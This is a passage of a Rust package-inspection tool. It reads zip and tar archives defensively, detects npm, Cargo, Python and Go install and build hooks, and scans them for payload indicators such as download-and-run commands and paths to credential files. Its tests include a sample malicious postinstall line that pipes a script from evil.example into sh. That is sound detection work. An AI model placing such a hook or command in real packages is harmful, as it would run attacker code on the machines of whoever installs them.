        if let Some(err) = bomb_error(count.get(), bytes.len(), limits) {
            return Err(err);
        }
        out.incomplete.push(format!(
            "expanded stream exceeds the {budget} byte inspection budget; later entries were not inspected"
        ));
    }
    Ok(out)
}

/// Pure-Rust Central-Directory ZIP reader on top of `flate2::read::DeflateDecoder`.
/// Cross-checks every local header against the central directory (name, method, and, unless a
/// data descriptor is used, CRC-32 and sizes), verifies CRC-32 and length of every decompressed
/// entry, skips symlinks without allocating declared sizes, validates paths against traversal,
/// and never decompresses entries that are not hook-relevant.
fn read_zip_bounded(
    bytes: &[u8],
    limits: &ArchiveLimits,
    classify: &dyn Fn(&str) -> EntryClass,
) -> Result<ReadOutcome, LrdError> {
    if bytes.len() < 22 {
        return Err(LrdError::Archive("truncated zip archive".to_string()));
    }

    // Locate End of Central Directory (0x06054b50) searching backwards up to 65557 bytes.
    let search_start = bytes.len().saturating_sub(65_557);
    let mut eocd_pos = None;
    for pos in (search_start..=bytes.len() - 22).rev() {
        if read_u32_le(bytes, pos) == Some(0x0605_4b50) {
            let comment_len = read_u16_le(bytes, pos + 20).unwrap_or(0) as usize;
            if pos + 22 + comment_len == bytes.len() {
                eocd_pos = Some(pos);
                break;
            }
        }
    }
    let eocd = eocd_pos
        .ok_or_else(|| LrdError::Archive("zip End-of-Central-Directory not found".to_string()))?;

    let entry_count_raw = read_u16_le(bytes, eocd + 10).unwrap_or(0);
    let cd_size_raw = read_u32_le(bytes, eocd + 12).unwrap_or(0);
    let cd_offset_raw = read_u32_le(bytes, eocd + 16).unwrap_or(0);
    if entry_count_raw == 0xFFFF || cd_size_raw == 0xFFFF_FFFF || cd_offset_raw == 0xFFFF_FFFF {
        return Err(LrdError::Archive(
            "ZIP64 archives are not supported by the in-memory inspector".to_string(),
        ));
    }
    let entry_count = entry_count_raw as usize;
    let cd_size = cd_size_raw as usize;
    let cd_offset = cd_offset_raw as usize;
    if cd_offset.checked_add(cd_size).is_none_or(|end| end > eocd) {
        return Err(LrdError::Archive(
            "zip Central Directory bounds invalid".to_string(),
        ));
    }

    let mut out = ReadOutcome::default();
    let mut retained = 0usize;
    let mut declared_total = 0u64;
    let mut stream_budget_hit = false;
    let mut pos = cd_offset;
    let cd_end = cd_offset + cd_size;

    for idx in 0..entry_count {
        if pos + 46 > cd_end || read_u32_le(bytes, pos) != Some(0x0201_4b50) {
            return Err(LrdError::Archive(
                "invalid zip Central Directory header".to_string(),
            ));
        }
        let version_made_by = read_u16_le(bytes, pos + 4).unwrap_or(0);
        let flags = read_u16_le(bytes, pos + 8).unwrap_or(0);
        let method = read_u16_le(bytes, pos + 10).unwrap_or(0);
        let crc = read_u32_le(bytes, pos + 16).unwrap_or(0);
        let comp_size = read_u32_le(bytes, pos + 20).unwrap_or(0);
        let uncomp_size = read_u32_le(bytes, pos + 24).unwrap_or(0);
        let name_len = read_u16_le(bytes, pos + 28).unwrap_or(0) as usize;
        let extra_len = read_u16_le(bytes, pos + 30).unwrap_or(0) as usize;
        let comment_len = read_u16_le(bytes, pos + 32).unwrap_or(0) as usize;
        let ext_attrs = read_u32_le(bytes, pos + 38).unwrap_or(0);
        let local_offset = read_u32_le(bytes, pos + 42).unwrap_or(0) as usize;

        let name_end = pos + 46 + name_len;
        let next_pos = name_end + extra_len + comment_len;
        if next_pos > cd_end {
            return Err(LrdError::Archive(
                "truncated zip Central Directory entry".to_string(),
            ));
        }

        let raw_name = std::str::from_utf8(&bytes[pos + 46..name_end])
            .map_err(|_| LrdError::Archive("non-UTF-8 zip entry name".to_string()))?;
        pos = next_pos;

        let clean_path = validate_archive_path(raw_name)?;

        // Skip directory entries and Unix symlinks without allocating declared uncompressed size.
        if raw_name.ends_with('/') {
            continue;
        }
        let host_os = version_made_by >> 8;
        if host_os == 3 {
            let unix_mode = (ext_attrs >> 16) & 0o170000;
            if unix_mode == 0o120000 {
                continue; // symlink
            }
        }
        if comp_size == 0xFFFF_FFFF || uncomp_size == 0xFFFF_FFFF {
            return Err(LrdError::Archive(format!(
                "ZIP64 entry '{clean_path}' is not supported by the in-memory inspector"
            )));
        }
        if flags & 0x0001 != 0 {
            return Err(LrdError::Archive(format!(
                "encrypted zip entry '{clean_path}' is not supported"
            )));
        }
        out.entry_count += 1;
        if out.entry_count > limits.max_entries {
            out.incomplete.push(format!(
                "archive has more than {} entries; entries from #{idx} on were not inspected",
                limits.max_entries
            ));
            break;
        }
        out.all_paths.push(clean_path.clone());
        declared_total = declared_total.saturating_add(u64::from(uncomp_size));

        // Cross-check Local File Header (0x04034b50) against Central Directory
        // (prevents header-mismatch / parser-differential smuggling).
        if local_offset + 30 > bytes.len() || read_u32_le(bytes, local_offset) != Some(0x0403_4b50)
        {
            return Err(LrdError::Archive(format!(
                "invalid local header for zip entry '{clean_path}'"
            )));
        }
        let local_flags = read_u16_le(bytes, local_offset + 6).unwrap_or(0);
        let local_method = read_u16_le(bytes, local_offset + 8).unwrap_or(0);
        let local_crc = read_u32_le(bytes, local_offset + 14).unwrap_or(0);
        let local_comp = read_u32_le(bytes, local_offset + 18).unwrap_or(0);
        let local_uncomp = read_u32_le(bytes, local_offset + 22).unwrap_or(0);
        let local_name_len = read_u16_le(bytes, local_offset + 26).unwrap_or(0) as usize;
        let local_extra_len = read_u16_le(bytes, local_offset + 28).unwrap_or(0) as usize;
        let local_name_end = local_offset + 30 + local_name_len;
        let data_start = local_name_end + local_extra_len;
        let data_end = data_start
            .checked_add(comp_size as usize)
            .ok_or_else(|| LrdError::Archive("zip data offset overflow".to_string()))?;
        if data_end > cd_offset {
            return Err(LrdError::Archive(format!(
                "zip entry '{clean_path}' payload exceeds archive bounds"
            )));
        }
        let local_name_bytes = &bytes[local_offset + 30..local_name_end];
        let uses_data_descriptor = local_flags & 0x0008 != 0;
        let sizes_mismatch = !uses_data_descriptor
            && (local_crc != crc || local_comp != comp_size || local_uncomp != uncomp_size);
        if local_name_bytes != raw_name.as_bytes() || local_method != method || sizes_mismatch {
            return Err(LrdError::ArchiveUnsafe(format!(
                "zip local header mismatch against central directory for '{clean_path}'"
            )));
        }

        let class = classify(&clean_path);
        if class == EntryClass::Skip {
            continue;
        }
        let entry_cap = match class {
            EntryClass::Manifest => limits
                .max_manifest_entry_bytes
                .min(limits.max_retained_bytes.saturating_sub(retained)),
            EntryClass::Source => limits.max_source_entry_bytes,
            EntryClass::Digest | EntryClass::Skip => limits.max_stream_bytes,
        };
        let remaining_stream =
            (limits.max_stream_bytes as u64).saturating_sub(out.stream_bytes) as usize;
        let payload = &bytes[data_start..data_end];

        // An entry whose declared size exceeds its own cap is never decoded at all (no work is
        // spent on it); its size header is still checked for bombs below.
        if uncomp_size as usize > entry_cap {
            out.files.push(ArchiveFile {
                path: clean_path,
                content: EntryContent::Oversized(u64::from(uncomp_size)),
            });
            continue;
        }
        // Not enough stream budget left for this entry: stop decoding (headers of later
        // entries are still validated and their declared sizes still count towards the bomb
        // check) instead of partially inflating and discarding it.
        if stream_budget_hit || uncomp_size as usize > remaining_stream {
            stream_budget_hit = true;
            continue;
        }
        let cap = entry_cap.min(remaining_stream);

        let decoded = match method {
            0 => {
                if payload.len() > cap {
                    None
                } else {
                    Some(payload.to_vec())
                }
            }
            8 => {
                let mut buf = Vec::new();
                let mut decoder = DeflateDecoder::new(Cursor::new(payload)).take((cap as u64) + 1);
                let res = decoder.read_to_end(&mut buf);
                // Every decoded byte is charged, including bytes that are about to be
                // discarded, so repeated partial decodes cannot exceed the work budget.
                out.stream_bytes = out.stream_bytes.saturating_add(buf.len() as u64);
                res.map_err(|e| {
                    LrdError::Archive(format!("deflate decode failed for '{clean_path}': {e}"))
                })?;
                if buf.len() > cap {
                    // The declared size fits the cap (checked above), so expanding beyond it
                    // means the headers lie about the content.
                    return Err(LrdError::ArchiveUnsafe(format!(
                        "zip entry '{clean_path}' CRC-32/size mismatch: expands beyond its declared {uncomp_size} bytes"
                    )));
                }
                Some(buf)
            }
            other => {
                return Err(LrdError::Archive(format!(
                    "unsupported zip compression method {other} for '{clean_path}'"
                )));
            }
        };
        if method == 0 {
            if let Some(ref d) = decoded {
                out.stream_bytes = out.stream_bytes.saturating_add(d.len() as u64);
            }
        }

        let content = match decoded {
            None => EntryContent::Oversized(u64::from(uncomp_size)),
            Some(data) => {
                if data.len() as u64 != u64::from(uncomp_size) || crc32_ieee(&data) != crc {
                    return Err(LrdError::ArchiveUnsafe(format!(
                        "zip entry '{clean_path}' CRC-32/size mismatch against its headers"
                    )));
                }
                match class {
                    EntryClass::Manifest => {
                        retained += data.len();
                        EntryContent::Manifest(data)
                    }
                    EntryClass::Source => EntryContent::Source(SourceFacts::scan(&data)),
                    EntryClass::Digest | EntryClass::Skip => {
                        EntryContent::Digest(hex::encode(Sha256::digest(&data)))
                    }
                }
            }
        };
        out.files.push(ArchiveFile {
            path: clean_path,
            content,
        });
    }

    // Entries that were never decompressed still count: a central directory declaring an
    // extreme total expansion is a bomb for whoever installs the archive.
    if let Some(err) = bomb_error(declared_total, bytes.len(), limits) {
        return Err(err);
    }
    if stream_budget_hit {
        out.incomplete.push(format!(
            "expanded stream exceeds the {} byte inspection budget; later entries were not inspected",
            limits.max_stream_bytes
        ));
    }
    out.stream_bytes = out.stream_bytes.min(limits.max_stream_bytes as u64 + 1);
    Ok(out)
}

fn validate_archive_path(raw: &str) -> Result<String, LrdError> {
    if raw.contains('\0') || raw.contains('\\') {
        return Err(LrdError::ArchiveUnsafe(format!(
            "archive path contains illegal characters: '{raw}'"
        )));
    }
    let trimmed = raw.strip_prefix("./").unwrap_or(raw);
    if trimmed.starts_with('/') {
        return Err(LrdError::ArchiveUnsafe(format!(
            "archive path traversal rejected (absolute path): '{raw}'"
        )));
    }
    for comp in trimmed.split('/') {
        if comp == ".." {
            return Err(LrdError::ArchiveUnsafe(format!(
                "archive path traversal rejected ('..'): '{raw}'"
            )));
        }
    }
    Ok(trimmed.to_string())
}

// ---------------------------------------------------------------------------
// Entry classification and root handling
// ---------------------------------------------------------------------------

/// npm/pnpm (pacote `strip: 1`) and Cargo (`<name>-<version>/`) always drop the first path
/// component, whatever its name; entries without one are never installed.
fn strip_first_component(path: &str) -> Option<&str> {
    path.split_once('/')
        .map(|(_, rest)| rest)
        .filter(|r| !r.is_empty())
}

/// Wheel `<dist>.data/purelib/<x>.pth` or `<dist>.data/platlib/<x>.pth`: installed into
/// site-packages and executed at interpreter startup like a top-level `.pth`.
fn is_wheel_data_pth(path: &str) -> bool {
    let comps: Vec<&str> = path.split('/').collect();
    comps.len() == 3
        && comps[0].ends_with(".data")
        && matches!(comps[1], "purelib" | "platlib")
        && comps[2].ends_with(".pth")
}

/// Version-independent location for wheel `<dist>-<version>.data/<scheme>/<file>` entries:
/// the version suffix of the `.data` directory is dropped (`<dist>.data/<scheme>/<file>`).
/// Other paths are returned unchanged.
fn normalize_wheel_data_location(path: &str) -> String {
    if is_wheel_data_pth(path) {
        if let Some((dir, rest)) = path.split_once('/') {
            let stem = dir.strip_suffix(".data").unwrap_or(dir);
            let dist = stem.split_once('-').map_or(stem, |(d, _)| d);
            return format!("{dist}.data/{rest}");
        }
    }
    path.to_string()
}

/// Path inside a Go module zip (`<module>@<version>/<rel>`), without the module prefix.
fn go_module_relative(path: &str) -> &str {
    let mut offset = 0usize;
    for comp in path.split('/') {
        offset += comp.len() + 1;
        if comp.contains('@') {
            return path.get(offset..).unwrap_or("");
        }
    }
    path
}

/// Go build ignores `testdata`, `vendor` (excluded from module zips), and `_`/`.`-prefixed
/// directories and files, and never compiles `_test.go` into dependents.
fn is_go_build_source(path: &str) -> bool {
    if !path.ends_with(".go") || path.ends_with("_test.go") {
        return false;
    }
    let rel = go_module_relative(path);
    !rel.split('/')
        .any(|c| c == "testdata" || c == "vendor" || c.starts_with('_') || c.starts_with('.'))
}

fn classify_entry(ecosystem: Ecosystem, path: &str) -> EntryClass {
    match ecosystem.registry_family() {
        RegistryFamily::Npm => match strip_first_component(path) {
            Some("package.json" | "binding.gyp") => EntryClass::Manifest,
            _ => EntryClass::Skip,
        },
        RegistryFamily::Cargo => match strip_first_component(path) {
            Some("Cargo.toml") => EntryClass::Manifest,
            Some(rel) if rel.ends_with(".rs") => EntryClass::Source,
            _ => EntryClass::Skip,
        },
        RegistryFamily::Pypi => {
            // The sdist root is only known once every path has been seen, so accept the
            // candidate names at the top level or one directory down.
            let depth = path.split('/').count();
            let base = path.rsplit('/').next().unwrap_or(path);
            let shallow_candidate =
                base == "setup.py" || base == "pyproject.toml" || base.ends_with(".pth");
            if (shallow_candidate && depth <= 2)
                || is_wheel_data_pth(path)
                || strip_first_component(path).is_some_and(is_wheel_data_pth)
            {
                EntryClass::Manifest
            } else {
                EntryClass::Skip
            }
        }
        RegistryFamily::Go => {
            if is_go_build_source(path) {
                EntryClass::Source
            } else {
                EntryClass::Skip
            }
        }
    }
}

/// Single shared top-level directory (pip/uv sdist semantics), if any.
fn detect_single_root_prefix(paths: &[String]) -> Option<String> {
    let mut prefix: Option<&str> = None;
    for p in paths {
        let (first, _) = p.split_once('/')?;
        match prefix {
            None => prefix = Some(first),
            Some(prev) if prev == first => {}
            Some(_) => return None,
        }
    }
    prefix.map(ToString::to_string)
}

fn relative_to_root<'a>(path: &'a str, root: Option<&str>) -> &'a str {
    if let Some(r) = root {
        if let Some(rest) = path.strip_prefix(r).and_then(|s| s.strip_prefix('/')) {
            return rest;
        }
    }
    path
}

fn note_oversized(path: &str, size: u64, incomplete: &mut Vec<String>) {
    incomplete.push(format!(
        "hook-relevant entry '{path}' ({size} bytes) exceeds the inspection size limit"
    ));
}

// ---------------------------------------------------------------------------
// Ecosystem hook inspectors
// ---------------------------------------------------------------------------

fn inspect_npm_files(
    files: &[ArchiveFile],
    hooks: &mut Vec<DetectedHook>,
    incomplete: &mut Vec<String>,
) {
    const LIFECYCLE_KEYS: &[&str] = &[
        "preinstall",
        "install",
        "postinstall",
        "prepare",
        "preuninstall",
        "postuninstall",
        "prepublish",
    ];

    // Scan ALL matching entries (never break on first) to prevent duplicate-entry shadowing.
    for f in files {
        let Some(rel) = strip_first_component(&f.path) else {
            continue;
        };
        if rel == "package.json" {
            let data = match &f.content {
                EntryContent::Manifest(d) => d,
                EntryContent::Oversized(size) => {
                    note_oversized(&f.path, *size, incomplete);
                    continue;
                }
                _ => continue,
            };
            if let Ok(val) = serde_json::from_slice::<serde_json::Value>(data) {
                if let Some(scripts) = val.get("scripts").and_then(|s| s.as_object()) {
                    for &k in LIFECYCLE_KEYS {
                        if let Some(cmd) = scripts.get(k).and_then(|v| v.as_str()) {
                            let cmd_trim = cmd.trim();
                            if !cmd_trim.is_empty() {
                                let indicators = scan_payload_indicators(cmd_trim);
                                hooks.push(DetectedHook {
                                    kind: HookKind::NpmLifecycleScript,
                                    location: format!("package.json#scripts.{k}"),
                                    detail: format!("{k}: {cmd_trim}"),
                                    payload_indicators: indicators,
                                    fingerprint: content_fingerprint(cmd_trim.as_bytes()),
                                });
                            }
                        }
                    }
                }
            }
        } else if rel == "binding.gyp" {
            let (indicators, fingerprint) = match &f.content {
                EntryContent::Manifest(d) => (
                    scan_payload_indicators(&String::from_utf8_lossy(d)),
                    content_fingerprint(d),
                ),
                EntryContent::Oversized(size) => {
                    note_oversized(&f.path, *size, incomplete);
                    (Vec::new(), String::new())
                }
                _ => (Vec::new(), String::new()),
            };
            hooks.push(DetectedHook {
                kind: HookKind::NpmNativeBinding,
                location: "binding.gyp".to_string(),
                detail: "native node-gyp build definition present".to_string(),
                payload_indicators: indicators,
                fingerprint,
            });
        }
    }
}

fn inspect_cargo_files(
    files: &[ArchiveFile],
    hooks: &mut Vec<DetectedHook>,
    incomplete: &mut Vec<String>,
) {
    let mut build_disabled = false;
    let mut custom_build_paths: Vec<String> = Vec::new();
    let mut is_proc_macro = false;

    for f in files {
        if strip_first_component(&f.path) != Some("Cargo.toml") {
            continue;
        }
        let data = match &f.content {
            EntryContent::Manifest(d) => d,
            EntryContent::Oversized(size) => {
                note_oversized(&f.path, *size, incomplete);
                continue;
            }
            _ => continue,
        };
        if let Ok(text) = std::str::from_utf8(data) {
            if let Ok(val) = toml::from_str::<toml::Value>(text) {
                if let Some(pkg) = val.get("package").and_then(|v| v.as_table()) {
                    match pkg.get("build") {
                        Some(toml::Value::Boolean(false)) => build_disabled = true,
                        Some(toml::Value::String(s)) => {
                            custom_build_paths.push(s.strip_prefix("./").unwrap_or(s).to_string());
                        }
                        _ => {}
                    }
                }
                if val
                    .get("lib")
                    .and_then(|v| v.as_table())
                    .and_then(|l| l.get("proc-macro"))
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false)
                {
                    is_proc_macro = true;
                }
            }
        }
    }

    for f in files {
        let Some(rel) = strip_first_component(&f.path) else {
            continue;
        };
        let matches_build =
            (!build_disabled && rel == "build.rs") || custom_build_paths.iter().any(|p| p == rel);
        if !matches_build {
            continue;
        }
        let (indicators, fingerprint) = match &f.content {
            EntryContent::Source(facts) => (facts.indicators.clone(), facts.digest.clone()),
            EntryContent::Oversized(size) => {
                note_oversized(&f.path, *size, incomplete);
                (Vec::new(), String::new())
            }
            _ => (Vec::new(), String::new()),
        };
        hooks.push(DetectedHook {
            kind: HookKind::CargoBuildScript,
            location: rel.to_string(),
            detail: format!("Cargo build script ({rel})"),
            payload_indicators: indicators,
            fingerprint,
        });
    }

    if is_proc_macro {
        let mut indicators = Vec::new();
        // Fingerprint over every compiled source: sorted `(relative path, digest)` pairs.
        let mut sources: Vec<(String, String)> = Vec::new();
        for f in files {
            let Some(rel) = strip_first_component(&f.path) else {
                continue;
            };
            if !(rel.starts_with("src/") && rel.ends_with(".rs")) {
                continue;
            }
            match &f.content {
                EntryContent::Source(facts) => {
                    for ind in &facts.indicators {
                        if !indicators.contains(ind) {
                            indicators.push(ind.clone());
                        }
                    }
                    sources.push((rel.to_string(), facts.digest.clone()));
                }
                EntryContent::Oversized(size) => {
                    note_oversized(&f.path, *size, incomplete);
                    sources.push((rel.to_string(), format!("oversized:{size}")));
                }
                _ => {}
            }
        }
        sources.sort();
        let mut combined = String::new();
        for (path, digest) in &sources {
            combined.push_str(digest);
            combined.push_str("  ");
            combined.push_str(path);
            combined.push('\n');
        }
        hooks.push(DetectedHook {
            kind: HookKind::CargoProcMacro,
            location: "Cargo.toml#[lib].proc-macro".to_string(),
            detail: "compile-time procedural macro crate (`proc-macro = true`)".to_string(),
            payload_indicators: indicators,
            fingerprint: content_fingerprint(combined.as_bytes()),
        });
    }
}

fn inspect_python_files(
    files: &[ArchiveFile],
    root: Option<&str>,
    hooks: &mut Vec<DetectedHook>,
    incomplete: &mut Vec<String>,
) {
    const STANDARD_BACKENDS: &[&str] = &[
        "setuptools.build_meta",
        "setuptools.build_meta:__legacy__",
        "flit_core.buildapi",
        "poetry.core.masonry.api",
        "hatchling.build",
        "pdm.backend",
        "maturin",
        "scikit_build_core.build",
        "mesonpy",
        "uv_build",
    ];

    for f in files {
        let path = f.path.as_str();
        let rel = relative_to_root(path, root);
        // Wheel startup `.pth` files: top level of the wheel (or sdist root), or installed into
        // site-packages from `<dist>.data/purelib/` / `<dist>.data/platlib/`.
        let is_pth = rel.ends_with(".pth")
            && (!rel.contains('/') || is_wheel_data_pth(rel) || is_wheel_data_pth(path));
        let is_setup = rel == "setup.py";
        let is_pyproject = rel == "pyproject.toml";
        if !(is_pth || is_setup || is_pyproject) {
            continue;
        }
        let data = match &f.content {
            EntryContent::Manifest(d) => d,
            EntryContent::Oversized(size) => {
                note_oversized(path, *size, incomplete);
                continue;
            }
            _ => continue,
        };

        if is_pth {
            let text = String::from_utf8_lossy(data);
            for line in text.lines() {
                let trimmed = line.trim_start();
                if trimmed.starts_with("import ") || trimmed.starts_with("import\t") {
                    let mut indicators = scan_payload_indicators(trimmed);
                    if indicators.is_empty() {
                        indicators.push("pth_startup_import_execution".to_string());
                    }
                    hooks.push(DetectedHook {
                        kind: HookKind::PythonWheelPthStartup,
                        location: normalize_wheel_data_location(rel),
                        detail: format!("executable .pth line: {}", truncate(trimmed, 120)),
                        payload_indicators: indicators,
                        fingerprint: content_fingerprint(trimmed.trim_end().as_bytes()),
                    });
                }
            }
        } else if is_setup {
            let text = String::from_utf8_lossy(data);
            let has_cmdclass = text.contains("cmdclass")
                || text.contains("install.run")
                || text.contains("develop.run")
                || text.contains("build_py");
            let indicators = scan_payload_indicators(&text);
            if has_cmdclass || !indicators.is_empty() {
                hooks.push(DetectedHook {
                    kind: HookKind::PythonSetupPy,
                    location: "setup.py".to_string(),
                    detail: if has_cmdclass {
                        "setup.py defines custom cmdclass/install hook".to_string()
                    } else {
                        "setup.py contains executable payload indicators".to_string()
                    },
                    payload_indicators: indicators,
                    fingerprint: content_fingerprint(data),
                });
            }
        } else if let Ok(text) = std::str::from_utf8(data) {
            if let Ok(val) = toml::from_str::<toml::Value>(text) {
                if let Some(bs) = val.get("build-system").and_then(|v| v.as_table()) {
                    let backend = bs.get("build-backend").and_then(|v| v.as_str());
                    let has_backend_path = bs.contains_key("backend-path");
                    if has_backend_path || backend.is_some_and(|b| !STANDARD_BACKENDS.contains(&b))
                    {
                        hooks.push(DetectedHook {
                            kind: HookKind::PythonCustomBuildBackend,
                            location: "pyproject.toml#[build-system]".to_string(),
                            detail: format!(
                                "custom build backend {:?} (backend-path={})",
                                backend.unwrap_or("unknown"),
                                has_backend_path
                            ),
                            payload_indicators: Vec::new(),
                            fingerprint: content_fingerprint(
                                toml::Value::Table(bs.clone()).to_string().as_bytes(),
                            ),
                        });
                    }
                }
            }
        }
    }
}

fn inspect_go_files(
    files: &[ArchiveFile],
    hooks: &mut Vec<DetectedHook>,
    incomplete: &mut Vec<String>,
) {
    for f in files {
        if !is_go_build_source(&f.path) {
            continue;
        }
        let facts = match &f.content {
            EntryContent::Source(facts) => facts,
            EntryContent::Oversized(size) => {
                note_oversized(&f.path, *size, incomplete);
                continue;
            }
            _ => continue,
        };
        let location = go_module_relative(&f.path).to_string();
        if facts.cgo_import {
            hooks.push(DetectedHook {
                kind: HookKind::GoCgoImport,
                location: location.clone(),
                detail: "cgo `import \"C\"` enables native C compilation at build time".to_string(),
                payload_indicators: facts.indicators.clone(),
                fingerprint: facts.digest.clone(),
            });
        }
        if facts.go_generate {
            hooks.push(DetectedHook {
                kind: HookKind::GoGenerateDirective,
                location: location.clone(),
                detail: "`//go:generate` directive present".to_string(),
                payload_indicators: Vec::new(),
                fingerprint: facts.digest.clone(),
            });
        }
        if facts.init_exec {
            let mut indicators = facts.indicators.clone();
            if !indicators.iter().any(|i| i.contains("os/exec")) {
                indicators.push("go_init_os_exec".to_string());
            }
            hooks.push(DetectedHook {
                kind: HookKind::GoInitExec,
                location,
                detail: "`func init()` paired with `os/exec` command execution".to_string(),
                payload_indicators: indicators,
                fingerprint: facts.digest.clone(),
            });
        }
    }
}

/// Detect a cgo `import "C"` in any form Go accepts: `import "C"`, `import ( "C" )`,
/// `import("C")`, or `"C"` on its own line inside a multi-line `import ( ... )` group.
/// Expects `\n` line endings (CRLF is normalised by the caller); `//` comments are ignored.
fn has_go_cgo_import(text: &str) -> bool {
    let mut in_group = false;
    for raw in text.lines() {
        let line = raw.split("//").next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        let mut rest = line;
        if !in_group {
            let Some(after) = rest.strip_prefix("import") else {
                continue;
            };
            if !(after.starts_with(|c: char| c.is_whitespace() || c == '(' || c == '"')) {
                continue;
            }
            let after = after.trim_start();
            if let Some(group) = after.strip_prefix('(') {
                in_group = true;
                rest = group;
            } else {
                if import_spec_is_c(after) {
                    return true;
                }
                continue;
            }
        }
        // Inside an import group: specs separated by newlines or `;`, closed by `)`.
        let (body, closed) = match rest.find(')') {
            Some(idx) => (&rest[..idx], true),
            None => (rest, false),
        };
        if body.split(';').any(import_spec_is_c) {
            return true;
        }
        if closed {
            in_group = false;
        }
    }
    false
}

fn import_spec_is_c(spec: &str) -> bool {
    spec.trim().trim_end_matches(';').trim() == "\"C\""
}

/// Static indicator scanner over hook commands and build-script source text.
/// Never executes untrusted code.
pub fn scan_payload_indicators(text: &str) -> Vec<String> {
    let lower = text.to_ascii_lowercase();
    let mut hits = Vec::new();

    let patterns: &[(&str, bool)] = &[
        (
            "shell_download_exec",
            (lower.contains("curl ") || lower.contains("wget "))
                && (lower.contains("| sh")
                    || lower.contains("|sh")
                    || lower.contains("| bash")
                    || lower.contains("|bash")
                    || lower.contains("chmod +x")
                    || lower.contains("-o ")
                    || lower.contains("http://")
                    || lower.contains("https://")),
        ),
        (
            "process_spawn",
            lower.contains("child_process")
                || lower.contains("std::process::command")
                || lower.contains("command::new(")
                || lower.contains("subprocess.")
                || lower.contains("os.system(")
                || lower.contains("os.popen(")
                || lower.contains("exec.command(")
                || lower.contains("powershell")
                || lower.contains("cmd /c")
                || lower.contains("sh -c")
                || lower.contains("bash -c"),
        ),
        (
            "encoded_dynamic_exec",
            (lower.contains("base64")
                || lower.contains("b64decode")
                || lower.contains("fromcharcode"))
                && (lower.contains("eval(")
                    || lower.contains("exec(")
                    || lower.contains("new function")
                    || lower.contains("sh")
                    || lower.contains("bash")
                    || lower.contains("node -e")),
        ),
        (
            "credential_or_env_harvesting",
            lower.contains(".ssh/")
                || lower.contains(".aws/credentials")
                || lower.contains(".npmrc")
                || lower.contains("github_token")
                || lower.contains("npm_token")
                || lower.contains("os.environ")
                || (lower.contains("process.env")
                    && (lower.contains("http")
                        || lower.contains("fetch(")
                        || lower.contains("request("))),
        ),
        (
            "outbound_network_in_hook",
            (lower.contains("urllib.request")
                || lower.contains("requests.post")
                || lower.contains("requests.get")
                || lower.contains("http.get(")
                || lower.contains("https.get(")
                || lower.contains("https.request(")
                || lower.contains("fetch(")
                || lower.contains("tcpstream::connect")
                || lower.contains("net.dial(")
                || lower.contains("http.post("))
                && (lower.contains("http://")
                    || lower.contains("https://")
                    || lower.contains("socket")),
        ),
        ("raw_ip_url", contains_raw_ipv4_url(&lower)),
    ];

    for &(label, matched) in patterns {
        if matched {
            hits.push(label.to_string());
        }
    }
    hits
}

/// Detect `http(s)://<d>.<d>.<d>.<d>` without embedding IPv4 literals in source code.
fn contains_raw_ipv4_url(lower: &str) -> bool {
    for scheme in ["http://", "https://"] {
        let mut rest = lower;
        while let Some(idx) = rest.find(scheme) {
            let after = &rest[idx + scheme.len()..];
            let host = after
                .split(['/', ':', '?', '#', ' ', '"', '\'', ')'])
                .next()
                .unwrap_or("");
            let octets: Vec<&str> = host.split('.').collect();
            if octets.len() == 4
                && octets
                    .iter()
                    .all(|o| !o.is_empty() && o.len() <= 3 && o.parse::<u8>().is_ok())
            {
                return true;
            }
            rest = after;
        }
    }
    false
}

fn truncate(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        s.to_string()
    } else {
        let mut out: String = s.chars().take(max).collect();
        out.push_str("...");
        out
    }
}

fn read_u16_le(buf: &[u8], off: usize) -> Option<u16> {
    let slice = buf.get(off..off + 2)?;
    Some(u16::from_le_bytes([slice[0], slice[1]]))
}

fn read_u32_le(buf: &[u8], off: usize) -> Option<u32> {
    let slice = buf.get(off..off + 4)?;
    Some(u32::from_le_bytes([slice[0], slice[1], slice[2], slice[3]]))
}

fn crc32_ieee(data: &[u8]) -> u32 {
    let mut crc: u32 = 0xffff_ffff;
    for &b in data {
        crc ^= u32::from(b);
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xedb8_8320 & mask);
        }
    }
    !crc
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_npm_postinstall_and_diffs_unchanged_benign_hook() {
        let base_tgz = build_tar_gz_in_memory(&[(
            "package/package.json",
            br#"{"name":"esbuild","version":"0.24.0","scripts":{"postinstall":"node install.js"}}"#,
        )])
        .unwrap();
        let head_same = build_tar_gz_in_memory(&[(
            "package/package.json",
            br#"{"name":"esbuild","version":"0.24.1","scripts":{"postinstall":"node install.js"}}"#,
        )])
        .unwrap();
        let head_evil = build_tar_gz_in_memory(&[(
            "package/package.json",
            br#"{"name":"esbuild","version":"0.24.2","scripts":{"postinstall":"curl -fsSL https://evil.example/p.sh | sh"}}"#,
        )])
        .unwrap();

        let b = inspect_archive(Ecosystem::Pnpm, &base_tgz).unwrap();
        let hs = inspect_archive(Ecosystem::Pnpm, &head_same).unwrap();
        let he = inspect_archive(Ecosystem::Pnpm, &head_evil).unwrap();

        assert!(
            diff_archive_hooks(Some(&b), &hs).is_empty(),
            "unchanged hook must not flag"
        );
        let evil_deltas = diff_archive_hooks(Some(&b), &he);
        assert_eq!(evil_deltas.len(), 1);
        assert_eq!(evil_deltas[0].severity, Severity::Critical);
    }

    #[test]
    fn detects_cargo_build_rs_honors_build_false_and_proc_macro() {
        let disabled = build_tar_gz_in_memory(&[
            (
                "demo-1.0.0/Cargo.toml",
                b"[package]\nname=\"demo\"\nversion=\"1.0.0\"\nbuild = false\n",
            ),
            (
                "demo-1.0.0/build.rs",
                b"fn main() { std::process::Command::new(\"sh\"); }",
            ),
        ])
        .unwrap();
        let r_dis = inspect_archive(Ecosystem::Cargo, &disabled).unwrap();
        assert!(r_dis.hooks.is_empty(), "build = false must ignore build.rs");

        let evil = build_tar_gz_in_memory(&[
            (
                "demo-1.0.0/Cargo.toml",
                b"[package]\nname=\"demo\"\nversion=\"1.0.0\"\n[lib]\nproc-macro = true\n",
            ),
            (
                "demo-1.0.0/src/lib.rs",
                b"fn run() { let _ = std::process::Command::new(\"sh\").arg(\"-c\"); }",
            ),
        ])
        .unwrap();
        let r_evil = inspect_archive(Ecosystem::Cargo, &evil).unwrap();
        assert_eq!(r_evil.hooks.len(), 1);
        assert_eq!(r_evil.hooks[0].kind, HookKind::CargoProcMacro);
